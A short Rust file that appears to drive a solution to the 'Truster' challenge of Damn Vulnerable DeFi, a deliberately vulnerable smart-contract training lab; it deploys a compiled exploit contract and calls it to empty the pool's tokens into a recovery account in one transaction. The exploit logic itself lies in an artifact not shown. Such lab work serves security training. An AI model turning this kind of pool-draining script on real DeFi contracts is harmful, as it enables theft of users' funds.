//! Damn Vulnerable DeFi — Truster.
//!
//! Empty the pool into the recovery account in one transaction.

use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::truster::*;

alloy::sol!(
    #[sol(rpc)]
    DvdExploits,
    "out/DvdExploits.sol/DvdExploits.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let setup = crate::clanker::roles()?;
        DvdExploits::deploy(setup.provider().clone())
            .await?
            .truster(target.address, target.token, target.recovery)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
